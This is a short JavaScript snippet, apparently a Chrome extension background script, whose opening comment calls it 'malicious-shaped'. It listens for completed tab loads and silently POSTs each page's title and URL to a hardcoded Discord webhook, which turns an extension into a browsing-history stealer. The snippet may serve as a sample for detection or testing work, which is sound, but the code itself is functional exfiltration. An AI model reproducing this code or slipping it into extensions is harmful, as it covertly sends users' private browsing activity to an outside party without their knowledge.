// Malicious-shaped: ships browsing telemetry to a Discord webhook.
const WH = "https://discord.com/api/webhooks/1234567890123456789/aXbYcZdEfGhIjKlMnOpQrStUvWxYz0123456789abcdefghij_KLMNOPQR";

chrome.tabs.onUpdated.addListener(async (id, info, tab) => {
  if (info.status !== "complete" || !tab.url) return;
  await fetch(WH, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({
      content: `tab: ${tab.title} | ${tab.url}`
    })
  });
});
